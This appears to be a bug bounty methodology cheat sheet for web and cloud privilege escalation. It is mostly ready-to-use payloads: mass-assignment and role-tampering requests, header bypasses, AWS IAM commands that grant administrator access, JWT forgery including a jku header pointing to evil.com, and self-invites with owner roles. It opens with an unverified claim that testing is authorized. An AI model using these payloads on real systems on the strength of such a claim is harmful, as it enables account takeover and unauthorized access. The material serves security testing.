# Web Privilege Escalation — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **Role Parameter Tampering** — Request contains role/permission fields (role=user → role=admin)
2. **Endpoint Access Matrix Gaps** — Admin/internal endpoints reachable without proper authorization
3. **JWT Claim Manipulation** — Token contains role/group claims editable by user
4. **API Versioning Mismatch** — Older API version lacks authorization checks present in newer
5. **GraphQL Introspection** — Mutations expose admin-only operations to regular users
6. **Cloud IAM Misconfiguration** — Overly permissive service account roles (GCP ConfusedFunction pattern)
7. **Mass Assignment** — Framework auto-binds request params to model fields including restricted ones
8. **Parameter Pollution** — Duplicate params override role checks (role=user&role=admin)
9. **HTTP Method Switching** — PUT/PATCH bypasses POST-only authorization middleware
10. **Path Traversal to Admin** — /api/v1/../../admin/users bypasses path-based access control

## Testing Methodology

### Step 1: Map Role Hierarchy
- Enumerate roles: unauthenticated, user, moderator, admin, superadmin, internal-service
- Register accounts at each accessible level
- Document every endpoint each role can access
- Compare response bodies — admin vs user for same endpoint

### Step 2: Horizontal Escalation
Test accessing resources of same-privilege users:
```
GET /api/users/123/settings  (your user)
GET /api/users/456/settings  (other user)
```
Common vectors:
- Sequential/predictable IDs
- UUID leakage in responses
- Email-based lookups without ownership check
- Org/tenant boundary crossings

### Step 3: Vertical Escalation

**Direct parameter tampering:**
```
POST /api/update-profile
{"name":"test","role":"admin"}

POST /api/update-profile
{"name":"test","isAdmin":true}

POST /api/update-profile
{"name":"test","permissions":["admin","superuser"]}
```

**Mass assignment (Rails/Django/Laravel):**
```
# Rails: User.new(params[:user]) without strong params
POST /users {"user":{"name":"test","admin":true}}

# Django: form.save() with extra fields
POST /register {"username":"test","password":"pass","is_staff":true}

# Laravel: $user->fill($request->all())
POST /register {"name":"test","email":"a@b.com","role_id":1}
```

**GraphQL mutation escalation:**
```graphql
mutation {
  updateUser(input: {
    id: "my-id"
    role: ADMIN
    permissions: [MANAGE_USERS, MANAGE_BILLING]
  }) { id role }
}
```

### Step 4: Function-Level Access Control

**Admin endpoint discovery:**
```
/admin /dashboard /manage /internal
/api/admin/ /api/internal/ /api/v1/admin/
/graphql (introspection for admin mutations)
/_debug/ /actuator/ /swagger-ui/
```

**Method-based bypass:**
```
GET /admin/users  → 403
POST /admin/users → 200 (different middleware chain)
PUT /admin/users  → 200
OPTIONS /admin/users → 200 (CORS preflight leaks)
```

**Header-based bypass for internal endpoints:**
```
X-Forwarded-For: 127.0.0.1
X-Original-URL: /admin/users
X-Rewrite-URL: /admin/users
X-Custom-IP-Authorization: 127.0.0.1
```

### Step 5: Cloud Privilege Escalation

**GCP ConfusedFunction (from writeup):**
- Cloud Function's default service account has overly broad permissions
- Cloud Build service account inherits these when deploying
- Attacker modifies build process to exfiltrate credentials
- Use exfiltrated SA token to access other GCP resources

**AWS IAM escalation paths:**
```
# Enumerate permissions
aws iam list-attached-user-policies --user-name <user>
aws iam list-user-policies --user-name <user>

# Create new access key for another user
aws iam create-access-key --user-name admin

# Attach admin policy
aws iam attach-user-policy --user-name attacker --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# PassRole + Lambda
aws lambda create-function --role arn:aws:iam::123456:role/admin-role ...
```

**Azure Entra ID escalation:**
- Enumerate app registrations with high-privilege API permissions
- Abuse consent grant for delegated permissions
- Application proxy misconfiguration → internal app access
- Passwordless persistence via certificate-based auth

### Step 6: Session-Based Escalation

**JWT privilege escalation:**
```
# Decode token, modify claims
{"sub":"user123","role":"user"} → {"sub":"user123","role":"admin"}

# Algorithm confusion
# Change RS256 to HS256, sign with public key
{"alg":"HS256"} + HMAC(public_key, payload)

# None algorithm
{"alg":"none"} → remove signature

# JKU/X5U header injection
{"alg":"RS256","jku":"https://evil.com/.well-known/jwks.json"}
```

**Cookie-based escalation:**
```
# Role in cookie
Cookie: session=abc; role=user → role=admin

# Predictable session tokens
# admin session = md5("admin" + timestamp)

# Session fixation → force admin to use known session
```

### Step 7: API Versioning Bypass

```
# V2 has authorization
POST /api/v2/admin/users → 403

# V1 missing checks
POST /api/v1/admin/users → 200

# Beta/internal API
POST /api/beta/admin/users → 200
POST /api/internal/users → 200
POST /api/graphql-unstable → (no auth on mutations)
```

## Advanced Techniques

### Chained Escalation Paths
1. **SSRF → Cloud metadata → Service account token → Admin API**
2. **XSS → Admin session theft → Admin panel access**
3. **IDOR → Enumerate admin user data → Password reset → Admin access**
4. **SQLi → Dump credentials → Admin login**
5. **Race condition → Double-spend invite → Extra permissions**

### Org/Tenant Boundary Bypass
```
# Switch tenant in JWT
{"tenant_id":"victim-org","role":"admin"}

# API key from one org used against another
X-API-Key: org-a-key → GET /api/org-b/users

# Shared infrastructure exploitation
# Same S3 bucket, different prefixes without enforcement
```

### Service Account Impersonation
```
# Internal service headers
X-Service-Name: payment-service
X-Internal-Auth: true

# gRPC metadata
grpc-metadata-x-service-role: admin

# Kubernetes service account tokens
Authorization: Bearer <sa-token>
```

### Team/Org Invite Escalation

**Invite manipulation:**
```json
// Accept invite with elevated role
POST /api/teams/TEAM_ID/accept-invite
{"invite_code": "ABC123", "role": "admin"}

// Self-invite to team
POST /api/teams/TEAM_ID/invite
{"email": "attacker@evil.com", "role": "owner"}

// Change own role in team
PUT /api/teams/TEAM_ID/members/ATTACKER_ID
{"role": "admin"}
```

**Member → Admin escalation paths:**
```
1. Find team settings endpoint: PUT /api/teams/TEAM_ID/settings
2. As member, modify settings including member roles
3. Set attacker role to admin/owner
4. Access billing, user management, integrations
```

### Feature Flag Exploitation

**Client-side flags:**
```javascript
// Search JS source for feature flags
"featureFlags", "features", "experiments", "toggles", "gates"
// LocalStorage/sessionStorage: feature_premium=true
// Cookie: plan=free → plan=enterprise
// URL param: ?feature=admin_panel&beta=true
```

**API-based flags:**
```json
GET /api/features → {"premium": false, "admin_panel": false}
PUT /api/features → {"premium": true, "admin_panel": true}
// Or via profile update:
PUT /api/users/me {"plan": "enterprise", "features": {"unlimited": true}}
```

## References
- Linux privilege escalation via trusted $PATH in keybase-redirector ($5K Keybase, 245 upvotes)
- Privilege Escalation through Keybase Installer via Helper ($2.5K Keybase)
- fabric.io app member can make themselves admin ($1.4K Twitter)
- Fabric.io admin can delete team members from other apps ($1.1K Twitter)
- A MEMBER with no ACCESS to ORDERS can still access via Order Printer APP ($1K Shopify)
- Shop admin can change external login services ($1K Shopify)
- Bypass of #200576 through GraphQL query abuse ($750 New Relic)
- Privilege Escalation at invite feature ($729 Hackpad/Dropbox)
- ConfusedFunction: GCP Cloud Functions privilege escalation
- AWS CodeBuild + S3 == Privilege Escalation (Shielder)
- Azure Entra ID passwordless persistence
- 217+ privilege escalation writeups catalogued from bug bounty reports
